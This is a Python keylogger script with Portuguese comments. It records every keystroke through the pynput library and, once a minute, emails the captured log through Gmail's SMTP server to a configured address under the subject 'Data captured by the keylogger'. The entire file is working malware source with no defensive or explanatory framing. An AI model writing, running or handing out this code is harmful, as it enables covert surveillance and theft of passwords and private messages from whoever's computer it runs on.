import smtplib
from email.mime.text import MIMEText
from threading import Timer
from pynput import keyboard

log = "" 

# --- Configuração do Email ---

EMAIL_ORIGEM = ""
EMAIL_DESTINO = ""
SENHA_EMAIL = "" 
# -----------------------------

def enviar_email():
    global log
    if log: 
        try:
            msg = MIMEText(log)
            msg['SUBJECT'] = "Dados capturados pelo keylogger"
            msg['From'] = EMAIL_ORIGEM
            msg['To'] = EMAIL_DESTINO
            
            # Conexão com o servidor SMTP do Gmail
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls() # Inicia conexão segura
            server.login(EMAIL_ORIGEM, SENHA_EMAIL)
            server.send_message(msg)
            server.quit()
            
            print("Log enviado por email.")
            
        except Exception as e:
            print(f"Erro ao enviar email: {e}")
        
    log = "" 
    

    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        # Trata as teclas especiais mais comuns
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "<BS>"
        else:
            # Ignora outras teclas especiais para um log mais limpo
            pass

print("Iniciando keylogger com envio de email. Rodando em segundo plano.")


enviar_email()


with keyboard.Listener(on_press=on_press) as listener:
    listener.join()